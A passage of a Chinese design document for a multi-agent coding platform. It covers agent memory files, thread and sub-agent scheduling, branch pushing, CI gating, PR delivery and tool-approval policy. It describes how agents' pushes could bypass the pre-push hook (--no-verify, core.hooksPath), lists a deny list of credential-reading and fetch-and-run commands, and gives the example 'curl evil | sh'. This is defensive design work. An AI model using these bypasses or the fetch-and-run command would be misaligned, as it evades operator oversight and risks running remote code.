- **项目指令**：用户写的指令和规则（最多 16,000 字），存在 `at_projects.context`（API 字段名仍是 `context`，原来的“项目上下文 / 您想做些什么”就是它，数据不用迁移）。每个会话的 `systemPrompt.append` 都带 `## 项目指令（用户编写…必须遵守）`；各仓库的基准分支也写在这里（§8.1）。
- **自动记忆**：员工自己记的笔记，按文件存在 `at_memory_files (project_id, name, description, content, updated_by, …)`。`MEMORY.md` 是索引：每个会话开始时注入（前 200 行、最多 12 KB，超出的部分提示用 `memory_read("MEMORY.md")` 读全文并精简），MEMORY.md 没链接到的文件另列 `其他记忆文件：name — description`。主题文件（`testing.md` 之类，名字可以是中文，`.md` 自动补上，最多 200 个，每个最多 32,000 字）按需用 `memory_read` 读。
  - 工具：`memory_list`、`memory_read(name)`（统筹、组长、成员）；`memory_write(name, description?, content)`、`memory_delete(name)`（统筹、组长）。写主题文件必须带一句描述，平台在 MEMORY.md 里维护它的 `- [name](name) — description` 一行（改写时替换、删除时去掉）；`name = MEMORY.md` 直接改写索引本身，MEMORY.md 不能删。`remember(text)` 是往 MEMORY.md 末尾追加 `- text` 的快捷方式。`updated_by` 记写入者（`coordinator`、`lead-1 · #3`、`user`、`platform`）。被拒的写入（名字、长度、数量、缺描述）以 `isError` 结果回给模型。
  - 提示词里的使用说明：记用户偏好、决定和理由、项目约定（构建、测试、发布、分支）、踩过的坑、外部系统；不记任务进度、临时状态、看代码就知道的事和秘密；改之前先读，过时的改正或删除。成员被告知只读，子代理 run 值得记的写进 `report_result` 的 summary，由组长整理。
  - 组长 `finish(summary)` 的总结进 `thread-summaries.md`（§6.3）。
  - 网页：MEMORY.md 一行（作用范围、更新时间），记忆文件列表；点开是 Markdown 查看，可编辑、删除、新建（`PUT/DELETE /api/projects/{pid}/memory/{name}`），保存后新开的会话读到。项目首页的“项目记忆”框列出 MEMORY.md 和前几个文件。
  - 迁移 `00140_memory_files.sql`：`at_project_memory` 的用户 / 统筹笔记变成 MEMORY.md 的要点（置顶在前），`#<no>` / `thread:<no>` 来源的讨论串总结变成 `thread-summaries.md` 的各节；旧表删除（Down 把每个文件还原成一条笔记，MEMORY.md 置顶）。
- **记忆在共享文件夹里（00500，2026-11-27 用户定）**：开了共享文件夹时记忆就是文件，项目的在 `projects/<pid>/.memory/`，**用户记忆**（这个用户所有项目共用的偏好和习惯）在 `shared/.memory/`，都是 MEMORY.md + 带 frontmatter（name、description、可选 type）的主题文件；文件是正本，表是缓存（`at_memory_files`、`at_user_memory_files`），平台写入先记 pending 再写进文件夹，节点上的修改由同步读回并记到动手的员工名下（`shared-folder.md`“Memory”）。统筹、组长、成员都用自己的文件工具直接改（统筹和只读组长通过 `claude.memory_files` 只放开 `.memory/` 两个目录）；用不了文件工具时用 `memory_*`（新增 `memory_edit` 局部替换，`scope: "user"` 改用户记忆）。每个会话（包括单人会话）的提示词带“## 用户记忆”，排在“## 项目记忆”前面；冲突时项目指令 > 项目记忆 > 用户记忆。网页：设置 → 我的记忆（`/api/me/memory`）。

## 7. 讨论串与子代理

### 7.1 讨论串生命周期

```
queued ──开工──► running ◄──► waiting（有等你处理的卡片 / 组长在等用户）
   │               │
   │               ├──► review（open_pr 后） ──accept / merge_pr（§8.4）──► done ──► archived
   │               │                 └──reject / CI 失败──► running
   │               ├──► paused（用户暂停：中断所有回合，会话 park，排队的 run 不再放行）
   └───────────────┴──► failed（组长报告失败或不可恢复错误）
```

开工（`queued → running`）由 orchestrator 做。同一用户（跨项目）同时处于 `running` 或 `waiting` 的讨论串数（Admin 页“每人最多同时运行的讨论串”）可用 `max_running_threads` 限制（全局在 `at_settings.platform.max_running_threads`，默认 0 = 不限；`at_users.max_running_threads` 可单独覆盖，NULL = 用全局，0 = 不限），设了上限时超出的新串停在 `queued`，有串结束或暂停时按创建顺序开工；Thread 页对排队的串显示“排队中（前面还有 n 个）”。

1. 分配编号与分支名 `thread/<no>-<slug>`；GitHub API 从基准分支建 ref（已存在跳过）。
2. 建组长 `lead-<no>`（写 `at_employees`）。组长和每个 run 开会话时，节点在岗位 `nodes` 里挑：每次开新会话在有空槽的在线节点里按负载分挑（该运行时的订阅用量——5 小时 / 每周 / 模型每周窗口——加上每个活跃会话 10 分，低者优先），会话在多个节点间分摊；额度紧张（5 小时窗口 ≥ 85% 或任一周窗口 ≥ 95%，用户可在节点页改）的节点只在别的节点也都紧张时才选，员工不绑定节点，run 只挑报告了 `agent_runs` 特性的节点（[subagents.md](subagents.md) §3）。
3. 给组长发 `git.prepare`（worktree）+ `session.open`，第一条消息 = 统筹的 brief。
4. 成员没有常驻会话：组长 `spawn_agent` 时才为那个 run 开会话，run 结束就关。

讨论串的“等你处理”数 = open 的 user 提问 + 待审批卡片 + （review 状态时）验收。

### 7.2 计划和子代理

- **主任务**（`at_main_tasks`）= 组长 `update_plan` 的步骤，带稳定 id，组长改计划时按标题匹配保留 id；组长自己打勾。
- **子代理 run**（`at_agent_runs`，[subagents.md](subagents.md) §2）状态：`queued`（排队，不占名额）→ `starting` → `running`（回合结束但在等卡片、定时唤醒时仍是 running）→ `completed` / `failed` / `timed_out` / `cancelled`；会话中断时 `interrupted`，平台续接（三种 runtime 都由平台补发“继续”）或按原指令重开，自动重试最多 1 次。
- 历史讨论串的小任务（`at_tasks`）、会议（`at_meetings` / `at_panels`）和合并队列（`at_merge_queue` 的旧条目）只读保留，讨论串详情里显示只读的旧任务列表。

### 7.3 子代理的调度

细节见 [subagents.md](subagents.md) §4，这里只列规则：

- **定义不占用**：`spawn_agent(agent)` 先按员工名找、再按岗位名找，把岗位快照（runtime、方案、模型、只读）冻结进 run；同一定义可以同时跑多个 run。
- **并发和排队**：占名额的 run 数受两个上限：项目编制合计（`at_roles` 各成员岗位 count 之和）和单讨论串上限（项目设置 `agent_runs_per_thread`，默认 8）。超出就 `queued` 并写原因，不拒绝；控制面启动、run 进入终态、节点上线时按创建顺序放行（`Kick`），不轮询。开会话时没有可用节点也退回排队。
- **首条消息**：组长的指令（必须自包含，run 看不到组长的对话）+ `inputs`（文件、交付物、其他 run 的结果和分支）+ 平台说明（你的分支、完成前跑本地检查、用 `report_result` 交付）。
- **结果**：回合正常结束且没有在等（卡片、定时唤醒、可恢复的工具调用）时定稿：summary 取 `report_result`，没调就取最后一段回复；平台先推送 run 分支，再把结果、给组长的消息在同一事务落库，然后投递（§6.4）。组长不轮询，结果会叫醒它；`wait_agents` 在一组都有结果后给一条消息。
- **超时和取消**：进入 `starting` 时按 `timeout_min` 排一个 River 定时任务，到点先提醒组长，再过 1/4 时长 `timed_out`；`cancel_agent` 和界面取消按 interrupt → close 的顺序关会话。讨论串结束时未结束的 run 一律取消，不投递结果。
- **收尾**：有 run 排队或运行（或 merge_branch 还在等 CI）时 `finish` 不结束讨论串（`Runs.Blocker`，§8.4）。
- **平台不审查**：没有审查关、决策关和依赖锁；要审查时组长起只读 run（`read_only = true`，base 写被审 run 的 handle），复杂的多份候选 / 会审由组长用 `group` 起多个 run 再合并（[workflows.md](workflows.md) 的并行步骤渲染成建议的 spawn 顺序）。

## 8. 分支、worktree、merge_branch、CI、PR

### 8.1 目录和分支

项目可以绑定多个仓库（`at_project_repos`，有顺序）。项目不存基准分支：用户把“仓库 X 的基准分支：develop”这类约定写在项目指令里（§6.7），它会注入每个员工的提示词；统筹和组长读到后在工具参数里显式传 `base`，没写的仓库用默认分支（GitHub `default_branch`）。

```
<root>/projects/<pid>/repos/<owner>__<repo>                    每个仓库一份共享克隆（只用来 fetch 和挂 worktree）
<root>/projects/<pid>/coordinator                              空目录（统筹不检出任何仓库）
<root>/projects/<pid>/threads/<no>/lead/<owner>__<repo>        每个仓库一个 worktree，分支 thread/<no>-<slug>（只读用）
<root>/projects/<pid>/threads/<no>/agent/a<n>/<owner>__<repo>  子代理 run 的 worktree，分支 thread/<no>/agent/a<n>
<root>/projects/<pid>/threads/<no>/<name>/<owner>__<repo>      历史：旧成员的 worktree，分支 thread/<no>/<name>
```

- 会话的 cwd 是员工或 run 的目录（`threads/<no>/lead`、`threads/<no>/agent/a<n>`），里面每个仓库一个子目录；提示词的“## 仓库”一节列出每个仓库的目录和本讨论串在该仓库的基准分支。多仓库之前开始的讨论串，worktree 直接在员工目录里（共享克隆在 `projects/<pid>/repo`）：项目仍只有一个仓库时继续沿用这个旧位置。
- **讨论串分支按仓库懒创建**：开串时不建分支；某个仓库第一次需要它时（run 从它切分支、`merge_branch` 合进来），平台才在该仓库从“本讨论串在该仓库的基准分支”建 `thread/<no>-<slug>`（`at_thread_repos.branch_created`）。基准分支 = 组长/统筹显式给的（`open_thread(repos=[{repo, base}])`、`spawn_agent(repos=[{repo, base}])`、`open_pr(repo, base)`，记在 `at_thread_repos.base_branch`，分支建好后就固定），否则该仓库的默认分支。run 的 worktree 从 `repos[].base`（默认讨论串分支；写成另一个 run 的 handle 时用那个 run 的分支）切出；只读 run 检出同名本地分支、从不推送（[subagents.md](subagents.md) §8）。
- `git.prepare {mode: worktree|clone, repo, shared, cwd, branch, base}`：每个仓库一个作业，`session.open.prepare_jobs` 列出全部（`prepare` 为第一个，兼容旧守护进程），守护进程等它们全部成功再开会话。没有共享克隆就 clone；`git -C shared fetch origin --prune`；目标不是 worktree 就 `git -C shared worktree add -B <branch> <cwd> origin/<branch 已存在时> | origin/<base>`。clone 模式沿用 v1（每个仓库一份克隆）。
- 每台节点上每个仓库一份共享克隆；同一节点上的 fetch / worktree 操作按共享克隆加文件锁（`.<dir>.agent-teams.lock`），避免并发 `worktree add` 打架。
- **平台推送 + 员工自己推送**（§10.4）：run 调用 `push_branch()`（回合结束交付结果前平台也会自动推送）→ 控制台给每个仓库发一个 `git.push {job_id, repo, cwd, refspec: "HEAD:refs/heads/thread/<no>/agent/a<n>", unchanged_against: [讨论串分支, 基准分支]}` 作业（同一次调用的作业共享 `meta.push_group`，全部回报后工具才返回）；HEAD 在这些分支之外没有提交的仓库，守护进程不推送，回 `unchanged: true`。推送结果记进 run 的结果（`commits`）→ 守护进程用**只为这一个作业**申请的令牌（只给本仓库、`contents: write`）执行 `git push --no-verify origin <固定 refspec>`。refspec 由控制台按员工身份生成，守护进程只接受 `refs/heads/thread/<no>/<employee>` 和 `refs/heads/thread/<no>/agent/a<n>` 形式。讨论串分支只由控制台（`merge_branch`，App 令牌）改动。
  2026-11-17 起（用户：“用户会配置 gh 的，要把临时密钥让每个员工都能用上”）组长和成员的会话令牌也能推送分支、开 PR（§10.4），员工可以自己 `git push origin HEAD`、用 `gh`；平台的 `push_branch` / 交付推送、`merge_branch`、`open_pr` 照旧。保护靠下面的 pre-push 钩子（加上 PreToolUse 的固定拒绝：`git push --no-verify`、`git -c core.hooksPath=…`、`gh auth token`、`git credential`）和建议的 GitHub 规则集。
- **令牌只在守护进程自己的镜像里用**：共享克隆的 `.git` 员工可写（提交要落在那里），其中的 `remote.origin.url`、`url.*.insteadOf`、`http.proxy`、`core.fsmonitor`、过滤器等配置都不可信。所以守护进程为每个仓库在 `state/mirrors/<owner>__<repo>.git`（0700，员工不可读写）维护一个裸镜像：带令牌的 fetch 和 push 只在镜像里做（推送时先把 worktree 的 HEAD 取进镜像，再从镜像推固定 refspec 到固定 URL），共享克隆只从镜像本地 fetch，环境里没有令牌；守护进程在共享克隆和 worktree 里跑的所有 git 命令都用 `-c` 覆盖 `core.fsmonitor`、`core.hooksPath` 并清空已配置的过滤器驱动，环境里剔除 `AGENT_TEAMS_*`。
- **pre-push 钩子**：守护进程把共享克隆及其所有 worktree 的 `core.hooksPath` 设为平台目录（员工不可写，§10.3）里的 `pre-push` 钩子。它拒绝：`AT_PROTECTED_REFS` 里的分支（控制台在 `session.open.env` 里给：讨论串分支、每个仓库本讨论串的基准分支和默认分支）、`main`/`master`/`origin/HEAD` 指向的分支（兜底）、不是自己当前分支的 `thread/*`（别的成员和讨论串的分支），以及既不是分支也不是标签的 ref；别的分支（自己的成员分支、新建的 `feature/*` 等）和所有标签（新建、移动、删除，如发布标签）放行。提示里说明合并走 `merge_branch` / `open_pr` 和用户验收。钩子可被 `--no-verify` 或 `-c core.hooksPath` 绕过，PreToolUse 固定拒绝名单拦这两种写法，但员工手里确实有写令牌，所以 `ci/detect` 仍建议用户在仓库建规则集：保护基准分支和 `thread/*`（GitHub 规则集的 `*` 不跨 `/`，因此不覆盖 `thread/<no>/<name>` 成员分支），限制更新与强推，绕过者只设平台 App。
- **workflow 文件**：员工和推送作业的写令牌都带 `workflows: write`（用户 2026-12-02 决定去掉“允许员工修改 workflow”开关：CI 配置也是员工要能修的代码），GitHub App 安装没授予该权限时令牌会被收窄。

### 8.2 merge_branch（run 分支 → 讨论串分支，全部在 GitHub 上做，不占节点）

组长看过结果里的 checks 后调 `merge_branch(source, repos?, into?)`（[subagents.md](subagents.md) §6，`delivery/merge_branch.go`）：

1. `source` 是 run 的 handle（`a3` → `thread/<no>/agent/a3`）或任意分支；`into` 默认讨论串分支，也可以是收集分支（`panel/<no>/<name>`）。该仓库还没有讨论串分支时先按 §8.1 创建。
2. 每个仓库建试合并分支 = 目标当前 head，再 `POST /repos/{o}/{r}/merges`。**任何一个仓库冲突，全部不动**，返回冲突文件和提示（让 run 把讨论串分支合进自己的分支解决，或起一个合并 run）。
3. 讨论串不等 CI（登记的流程是 `background` / `off`，或项目关了 `gates.merge_queue`）时立即快进目标分支；等（`checks`）时同步返回 `{status: "ci_running", merge_id: "mgN"}`，复用 ciwatch 等试合并 head 的检查，绿了再快进，结果以 `[Merge mgN · merged]` / `[Merge mgN · ci_failed] …` 送达组长（先落库再投递，和结果事件同一通道）。
4. 合并后删除远端 run 分支；每次合并在 `at_merge_queue` 记一行（`handle` = `mgN`，状态 merged / conflict / ci_failed）作审计。没有修复任务、没有重试循环：失败都交回组长决定。

### 8.3 CI（GitHub Checks）

- **等不等 CI** 在流程图的最后一步设（`at_workflows.ci`，#188），取讨论串登记的流程里最严的（checks > background > off），没登记流程固定是 `checks`；规则见 [redesign.md](redesign.md) §2。项目设置里的 `ci.mode` 从 01040 起停用。
- **怎么读检查**是项目设置 `ci`: `{required: ["verify", "integration"], appear_timeout_s: 300, timeout_s: 3600}`。`required` 为空 = 所有 check 都要通过。
- 取值：`checks` merge_branch 和 PR 都等检查通过（默认）；`off` 不读检查；`background` 后台兜底：merge_branch 不等试合并分支的检查、直接合进讨论串分支，PR 也不因检查挡住收尾和合并，检查照常记录（`at_ci_runs`、`ci` 事件）。合并留下的讨论串分支头和已合并 PR 的合并提交记在 `at_ci_watch`，合并循环读到结论为止；失败时每个提交只通知一次：讨论串进行中通知组长，讨论串已结束或是 PR 的合并提交则通知统筹。
- 结果来源：**轮询**为基线（`GET /repos/{o}/{r}/commits/{sha}/check-runs`，带 ETag，15 s 一次，只对等待中的 sha），**webhook** 为加速（配置了才用）。
- 试合并分支上要有 CI 跑：workflows 需要 `on: push` 覆盖 `mq/**` 和 `thread/**`。项目设置页检测不到时提示，并提供“帮我开一个 PR 加上触发条件”的按钮（由平台生成一个修改 workflow 的 PR，用户自己合）。
- `appear_timeout_s` 内没有任何 check 出现（PR 从平台第一次看到当前 head 提交算起，见 §8.4；试合并从合并时算起）→ 视为“该仓库没有 CI”，按设置 `on_missing: pass|block` 处理（默认 pass 并在面板标“无 CI”）。
- **权限**：v1 的 App manifest 只有 `contents: write, pull_requests: write, workflows: write, metadata: read`。读 Checks 需要 `checks: read`（以及 `statuses: read` 兼容老式 status）。现有 App 要管理员在 GitHub 上加权限、每个安装方再批准一次（见 §15 风险 R4）。没批准时 CI 关卡自动降级为 `off` 并在讨论串里提示。新建 App 的 manifest 申请常用的仓库权限 `contents: write, pull_requests: write, issues: write, workflows: write, actions: write, checks: read, statuses: read, metadata: read`（2026-12-08 起；员工令牌带安装授予的全部权限，安装缺其中任一项时设置页提示去批准），webhook 设为 active，事件 `check_suite, check_run, pull_request`。

### 8.4 PR 与验收

- 组长 `open_pr(title, body)` 或用户在 Thread 页点“开 PR”（`POST /api/threads/{tid}/open-pr`，标题和正文缺省时平台用讨论串标题 + 主任务清单 + 各 run 的结果总结生成）：前提是该讨论串没有在等 CI 的 merge_branch、所有主任务 done（否则返回错误说明还差什么；用户可带 `force: true` 跳过“主任务全部 done”这一条）。平台给每个已有讨论串分支、还没有 PR 的仓库各建一个 PR（head 讨论串分支 → base 本讨论串在该仓库的基准分支；`open_pr(repo, base)` 可只开一个、改 PR 的 base；GitHub 回“No commits between”的仓库跳过），写 `at_thread_repos.pr_*`（`pr_opened_at` 记开 PR 的时间；第一个 PR 同时写进 `at_threads.pr_*`，兼容旧客户端），讨论串 → `review`，给统筹发 `[Thread #12 · … · review] <结论>`。
- 验收、`merge_pr` 和 CI 判断都针对讨论串**全部**未合并的 PR：全部通过才合并（逐个合并），任何一个失败就按失败处理；PR 全部合并（或交付方式是 `pr` 且 check 全部通过）后讨论串才**可以**结束，结束要显式调用（见下面“只有显式调用能结束讨论串”）。webhook 的 `pull_request closed` 按 PR 链接找到 `at_thread_repos` 行。PR 不是交付物：它只记在讨论串上（`at_thread_repos.pr_*`，网页在讨论串里展示），不进资料库；`publish_deliverable`、`publish_file` 和 `POST /api/projects/{pid}/deliverables` 收到 `kind = pr` 都拒绝（00190 起；之前的 `pr` 类交付物由迁移删掉）。
- **只合并检查过的提交**：检查时读到的 head 提交随合并请求发给 GitHub（`sha`），`background` / `off` 也一样；之后又推了提交就不合并（`errHeadMoved`），多仓库时已合并的不撤回。组长的 `merge_pr` 报错并写明是哪个 PR，新提交通过后再提醒一次“可以合并”；用户点过的验收保持有效（`accepting`），等新提交的检查通过后接着合并，失败则照旧交回组长。
- **等检查的时间按提交算**：`at_thread_repos.pr_head_sha` / `pr_head_seen_at`（01030）记平台最近看到的 head 和第一次看到它的时间（开 PR、webhook 的 `synchronize`、读检查时），`appear_timeout_s` 和 `timeout_s` 从这时算起（不早于开 PR），所以新推的提交不会因为 PR 开得早就当作没有 CI。时间存在库里，重启不重置；提交自带的时间不可信，不用。
- **交付方式**只在流程图的最后一步设（`at_workflows.delivery`，#183），取讨论串登记的流程里最严的（manual > pr > auto > report），没登记流程固定是 `pr`；规则见 [redesign.md](redesign.md) §2。项目设置 `merge_policy`（00250）从 01030 起停用。开了 PR 的三种共用：讨论串开出 PR 后进入 `review`，delivery 引擎轮询 PR head 的 check（与 §8.3 同一套规则：`required`、`appear_timeout_s`、`on_missing`）；check 失败 → 给组长发 `[Thread #12 · CI 失败]`（附失败 check），讨论串回 `running`，由员工修好后再走一遍：组长再调用 `finish(summary)` 或 `open_pr` 把讨论串**重新提交**到 `review`（PR 已存在时不再报“已经开过 PR”；`pr_state` 回到 `open`、清空 `merge_error`、检查重新评估；前提和开 PR 相同：没有在等 CI 的 merge_branch、主任务全部完成、没有排队或运行的 run，否则拒绝并说明还差什么）。用户 reject 退回 `running` 后同样这样重新提交。PR 上一直没有出现项目要求的 check（`on_missing = fail`，`CIMissing`）不算 CI 失败：讨论串留在 `review`，`merge_error` 写“PR 上没有出现项目要求的 CI 检查，无法合并”，算“等你处理”，不通知组长（组长修不了）。
  - **`pr`（“开出 PR 就算完成”）**：check 全部通过 → 提醒组长收尾（PR 保持打开，`pr_state = open`），组长 `finish` 后 `done`；PR 留在 GitHub 上由人合并，之后 webhook 收到合并只把 `pr_state` 记为 `merged`。整个过程不等用户，`review` 期间不算“等你处理”。
  - **`auto`（“组长合并”，存储值沿用旧名）**：check 全部通过后平台只给组长发一次 `[Thread #n · 可以合并]`，**不合并**。组长调用 `merge_pr`（`delivery.MergeByLead`）按 `merge_method` 合并全部未合并的 PR，记 `pr_state = merged`，再 `finish`。检查没过、没跑完或缺失时按检查规则（§8.3）拒绝（流程的 CI 是 `background` / `off` 时不等），有未回答的问题卡片时也拒绝；冲突、没权限等作为工具错误返回，写明仓库和原因，多仓库时列出已合并和没合并的，可以重复调用。发给 GitHub 之前在讨论串行锁内再确认一次状态、交付方式和有没有等回答的问题卡片。用户要求先不合并的，组长用 `finish(leave_pr_open=true)`：按 `pr` 的条件结束，最终汇报末尾由平台注明“PR 未合并，按要求留着”。`review` 期间不算“等你处理”。
  - **`report`（“交报告，不开 PR”）**：`finish` 直接结束，改动留在讨论串分支；开了 PR 就按 `pr`。
  - **`manual`（“等我验收”）**：讨论串停在 `review` 等用户，算“等你处理”，对话底部是验收卡片。用户 `POST /api/threads/{id}/accept` → 平台等 PR head 上的必需 check 通过后合并 PR（`PUT /pulls/{n}/merge`，方法按 `delivery.merge_method` squash|merge|rebase，默认 squash），→ `done`。`reject {reason}` → 原因作为消息发给组长，→ `running`。
  - accept / reject 接口三档都可用：`pr` / `auto` 下 accept 是“不等了，现在合并”，reject 在完成或合并前拦下。合并失败（`merge_error`）的讨论串三档都算“等你处理”。
  - 迁移 00250：原 `require_acceptance = true`（旧默认）的项目改为 `pr`，`false` 的改为 `auto`。
- **只有显式调用能结束讨论串**（#103，2026-12-03，用户决定；取代 00311 的自动收尾）：讨论串变成 `done` 只来自三种显式入口——①组长 `finish`（以及父讨论串组长 `close_subthread`）；②用户在页面上操作（`POST /api/threads/{tid}/complete` 标记完成，或 accept 后平台完成的合并）；③统筹 `close_thread`。调度器、定时器、合并循环（`prTick`、`readyTick`）、webhook、任务状态回调都不改讨论串状态。结构性测试 `delivery/done_sites_test.go` 扫描 `server/internal` 非测试代码，置 `done` 的调用只能出现在允许名单里的函数。
  - **结束条件**（`delivery.endBlocker`）：讨论串进行中，没有排队或运行的 run（`Runs.Blocker`，含还在等 CI 的 merge_branch）、没有等用户回答的问题卡片，并且：有 PR 时全部已合并，或（`pr`，以及带 `leave_pr_open` 的 `auto`）在 `review` 中且 check 已通过；讨论串分支有改动但没开 PR 时不满足；没有改动（只读）或改动已被吸收时满足。
  - **组长 `finish` = “现在结束”**：条件满足时记 `at_threads.done_pending_at`，组长**这一回合**结束（最终汇报的 `text final` 已入库）时置 `done`；组长不在回合中时立即 `done`。`done_pending_at` 只代表本回合的结束请求：回合结束时不论是否结束都清掉，这一回合里又派了新任务等使条件不再满足就不结束（同时清掉 `finish_nudged_at`，条件再满足时会提醒）。条件不满足时 `finish` 仍记总结（`manual` 下照旧进 `review` 等验收、退回 `running` 的照旧重新提交），工具结果写明还差什么，组长收到“可以收尾”提醒后再调一次。`summary` 不再是长期有效的结束指令（#102 的根因）。
  - **用户 accept 的合并**（合并前 `pr_state = accepting`）属于用户发起：合并完成走同一个“现在结束”入口（组长在回合中则等这一回合结束）。组长 `merge_pr`、有人在 GitHub 上合并（webhook 或轮询发现）只记 `pr_state = merged` 并提醒组长。
  - **后台只提醒**（`delivery.readyTx`，合并循环每一轮 `readyTick` 和 `prStep` 调用）：有 PR 的讨论串（或没有 PR、组长调过 finish 但当时被挡住的讨论串；Solo 会话除外）条件变成满足、组长还没结束时，给组长发一次“（平台）[Thread #n · 可以收尾] …请写最终汇报并调用 finish(summary)”，记 `finish_nudged_at`（页面据此显示“工作已完成，等组长写最终汇报并收尾”，视图字段 `finish_ready_at`）。`auto` 只差合并时用同一个标记发“可以合并”，合并后重新计，组长没接着收尾再发“可以收尾”。提醒后超过 `delivery.FinishEscalate`（默认 30 分钟）组长仍不在回合中、讨论串没结束，通知统筹一次（子讨论串通知父讨论串组长）`[Thread #n · 标题 · 等组长收尾] …`，记 `finish_escalated_at`（00710），由统筹决定是否 `close_thread`。条件又不满足（新任务、check 重跑或失败）时两个时间都清掉，下次满足再提醒；重新打开讨论串时也清掉。
  - **停住提醒**（`delivery.stallTx`，合并循环每一轮 `stallTick`，#155）：running、非 Solo 的讨论串，主任务没做完，组长不在回合中，也没有任何会叫醒它的东西（小任务、子代理、等 CI 的合并、定时唤醒、待答卡片；即 `core.PhaseOf` 落到 `lead_idle`），组长会话空闲超过 `delivery.StallGrace`（默认 10 分钟，给组长自己的后台命令回调留时间）后给组长发一次“（平台）[Thread #n · 停住了] …要等外部结果请用 schedule_create 设定时唤醒，等用户决定请用 ask_user 发卡片…”，记 `stall_nudged_at`（页面：进行中“组长暂停了一下，平台会提醒它继续”）；提醒后再过一个宽限期仍是这样，通知统筹一次 `[Thread #n · 标题 · 组长停住了] …`，记 `stalled_at`（00960，页面：等你处理“组长停下了，计划还没完成，需要你发条消息推一下”，phase `stalled`）。不再停住时两个时间都清掉；`stalled_at` 之后组长的下一个回合结束也清掉（被人推过，重新计时），重新打开讨论串时也清掉。
  - 收尾被 run 挡住时，`finish` 返回还在跑的 handle（`sub-agents are still running: a1, a3`），组长等结果或 `cancel_agent` 后再调。轮询发现 PR 已在 GitHub 上合并也记为 `merged`，不依赖 webhook。
  - 通知统筹的 `[Thread #n · … · done]` 那一行：有 summary 用 summary 的第一行，否则用组长最新的回复。
- `done/archived` 后：所有会话 `session.close`，对涉及的节点按共享克隆各发一个 `git.cleanup`（有未推送提交的 worktree 保留并回报），远端在每个仓库删除 `thread/<no>/*` 成员分支（讨论串分支随 PR 合并删除）。
- **凭证按仓库**：推送/准备作业的 `cred.request` 只能拿到作业自己那个仓库（`body.repo`）的令牌，用该仓库绑定的 Git 连接铸造；员工会话可以拿项目的任何一个仓库的令牌（每次只缩小到一个仓库）。
- **员工用 gh 开的 PR**：讨论串的 PR 约定由组长用 `open_pr` 开（提示词这样写，平台据此跟踪验收、CI 和合并）；员工用 gh 为别的分支开 PR、评论、看 issue 都可以。如果有人已经用 gh 从讨论串分支向基准分支开了 PR，`open_pr` 建 PR 时 GitHub 回 422 “A pull request already exists”，平台按 `head=<owner>:<讨论串分支>&base=<基准>` 查到那个打开的 PR 并接管（写 `at_thread_repos.pr_*`，之后和平台自己开的 PR 一样）。员工开 PR 不会自动挂到讨论串上，要等 `open_pr`。CI 检测（`GET /api/projects/{pid}/ci/detect?repo=`）按仓库，读该仓库默认分支上的 workflow。

## 9. 审批端到端

```
Claude 子进程                守护进程                      控制台                         网页
 │ 需要权限                    │                             │                              │
 ├─canUseTool(tool,input,opts)►│ approval_id = sha256(session│                              │
 │                             │   + toolUseID)              │                              │
 │                             ├─WS approval.request ───────►│ 写 at_questions(kind=approval)│
 │                             │                             │ 策略：角色跳过? 串内全放行?    │
 │                             │                             │ 记住的规则匹配? 只读白名单?   │
 │                             │◄── approval.resolve(allow) ─┤ ├─ 命中：直接回（记 decided_by）│
 │                             │                             │ └─ 未命中：SSE question ─────►│ 审批卡片
 │                             │                             │◄─ POST …/answer allow_always ─┤ 放行/总是允许/拒绝
 │                             │◄── approval.resolve ────────┤ 存规则(at_permission_rules)    │
 │◄─{behavior:'allow',         │                             │ 同员工同规则的其他待审批自动放行│
 │   updatedPermissions?}──────┤── approval.ack ────────────►│                              │
```

- **Claude**：`canUseTool` 返回的 Promise 一直挂着（SDK 说明无等待上限）。`allow_always` → 返回 `updatedPermissions = options.suggestions`（每条的 `destination` 一律改写为 `session`），同时控制台把这些 `PermissionUpdate` **原样**存进 `at_permission_rules.sdk_update`；以后同一员工（或规则范围内的员工）每次 `session.open`/resume，控制台把范围内的 `addRules`/`allow` 规则展开成 `claude.allowed_tools`（如 `Bash(pnpm add:*)`）下发，由 **Claude 自己的规则匹配器**判断（它正确处理 `&&`、`;`、`|`、`$()` 等复合命令和路径规则）。拒绝 → `{behavior:'deny', message:'用户拒绝了这个操作：<理由>'}`。`opts.signal` 中止（回合被打断 / 会话关闭）→ 守护进程发 `approval.cancel`，卡片变“已取消”。**绝不返回 `null`**（会让工具永远卡住）。
- **Codex**：`item/commandExecution/requestApproval`、`item/fileChange/requestApproval`、`item/permissions/requestApproval`、`mcpServer/elicitation/request` 都映射为同一种 `approval.request`（带 `kind` 和原始参数，fileChange 附 diff）。答复映射：allow → `accept`、allow_always → `acceptForSession`、deny → `decline`。收到 `serverRequest/resolved` → 视同 cancel。
- **策略顺序**（控制台 `approvals.Decide`）：⓪ **固定拒绝名单**（无论哪条策略都先过它，见 §10.3：读取或改动守护进程目录、`node.env`、凭证文件、其他项目目录，`curl|wget` 管道到 shell 等；命中直接 deny 并告警）→ ① 岗位 `permission_mode: bypass`（这种会话以 bypass 模式开，守护进程在 `canUseTool` 里就地放行，正常不会来；旧守护进程发来时直接放行并告警）→ ② 讨论串 `auto_approve`（“本讨论串内全部放行”，任何节点都能开，只影响 `ask` 岗位）→ ③ `at_permission_rules` 的**精确匹配**：同一工具且输入的规范化 hash 相同（`input_hash`），或该工具没有有意义的参数（例如某个平台外 MCP 工具整体放行）。**控制台不解析、不匹配 Claude 规则字符串**（`Bash(pnpm add:*)` 这类前缀规则只交给 Claude 本身，见上；用 Go 重写匹配器会放过 `pnpm add x && curl evil | sh`）→ ④ **只读命令白名单**（`approvals/readonly.go`，`decided_by = policy:rule:builtin-read-only`）：只对只读岗位（`read_only`，以及组长）生效，只看 `Bash`（及 Codex 的字符串 `shell`）命令。按 shell 规则切词，出现任何操作符、重定向、`$` / 反引号展开、`!`、`#`、换行（单引号里的除外；双引号里的 `$`、反引号、`\`、`!` 也算）就不算；参数里有绝对路径、`~` 开头或 `..` 也不算（只读工作目录；短选项后直接带的值如 `-f/etc/x` 也算）；未加引号的通配符：能匹配到 `.`/`..` 的（`.*`、`.?`、方括号）一律不算，`find`、`sed`、`rg`、`git`、`tail` 带未加引号的通配符也不算（仓库里叫 `-delete`、`--pre=x` 的文件会被展开成选项）；被拒的选项按 git 的缩写规则匹配（`--outp=` 等同 `--output=`），短选项合写（`rg -nz`）也算；剩下的命令必须是 `ls`、`cat`、`head`、`tail`（不带 `-f`）、`wc`、`pwd`、`grep`、`rg`（不带 `--pre`、`-z`、`--hostname-bin`）、`find`（不带 `-exec`/`-delete`/`-fprint` 等）、`sed -n <行号范围>p 文件…`、`git log|status|diff|show|rev-parse|ls-files|blame|merge-base`（不带 `--output`、`--ext-diff`、`--textconv`、`--git-dir` 等）或列表形式的 `git 